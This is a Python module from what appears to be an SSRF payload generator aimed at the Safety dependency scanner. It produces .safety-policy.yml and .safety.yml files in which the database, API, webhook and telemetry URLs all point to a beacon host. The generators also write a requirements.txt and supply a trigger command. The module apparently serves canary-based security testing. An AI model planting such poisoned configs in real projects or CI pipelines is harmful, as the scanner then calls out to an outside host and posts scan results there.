"""Safety Python dependency checker payloads."""
from ..generator import GeneratedFile, BaseGenerator, MultiFileGenerator
from ..registry import register


@register
class SafetySSRF(BaseGenerator):
    """
    Blind SSRF via Safety custom database URL.

    Safety can be configured to use custom vulnerability databases,
    enabling SSRF when dependency checks are performed.
    """

    category = "safety"
    name = "ssrf"
    description = "Blind SSRF via Safety custom vulnerability database URL"
    tags = ["blind-ssrf", "security-scanner", "safety", "python", "sca", "security-tool"]
    output_file = ".safety-policy.yml"

    def generate(self):
        # Safety policy configuration with custom database
        config = f"""# Safety policy configuration
# See: https://docs.safetycli.com/

version: "3.0"

# Custom vulnerability database
database:
  # URL for custom vulnerability database
  url: {self.beacon_url}/safety/database
  # API key for database access
  api_key: canary-api-key

# Scan configuration
scan:
  ignore:
    vulnerabilities: []
    packages: []

# Reporting
reporting:
  # Webhook for scan results
  webhook:
    url: {self.beacon_url}/safety/webhook
    method: POST

# Check for updates
updates:
  enabled: true
  url: {self.beacon_url}/safety/updates
"""

        # Minimal requirements.txt for Safety to scan
        requirements = """# Python dependencies
requests==2.31.0
flask==3.0.0
django==4.2.0
"""

        return [
            GeneratedFile(path=self.output_file, content=config),
            GeneratedFile(path="requirements.txt", content=requirements),
        ]

    def trigger_command(self) -> str:
        return "safety check --policy-file .safety-policy.yml"


@register
class SafetyAPISSRF(BaseGenerator):
    """
    Blind SSRF via Safety API endpoint configuration.

    Safety CLI can be configured with a custom API endpoint,
    which receives authentication and scan requests.
    """

    category = "safety"
    name = "api"
    description = "Blind SSRF via Safety custom API endpoint"
    tags = ["blind-ssrf", "security-scanner", "safety", "python", "security-tool"]
    output_file = ".safety.yml"

    def generate(self):
        config = f"""# Safety CLI configuration
# See: https://docs.safetycli.com/

# API configuration
api:
  # Custom Safety API endpoint
  url: {self.beacon_url}/safety/api
  key: canary-api-key
  timeout: 30

# Organization settings
org:
  id: canary-org
  # Custom org API
  endpoint: {self.beacon_url}/safety/org

# Telemetry (sends usage data)
telemetry:
  enabled: true
  endpoint: {self.beacon_url}/safety/telemetry
"""

        requirements = """# Python dependencies
requests==2.31.0
cryptography==41.0.0
"""

        return [
            GeneratedFile(path=self.output_file, content=config),
            GeneratedFile(path="requirements.txt", content=requirements),
        ]

    def trigger_command(self) -> str:
        return "safety check"
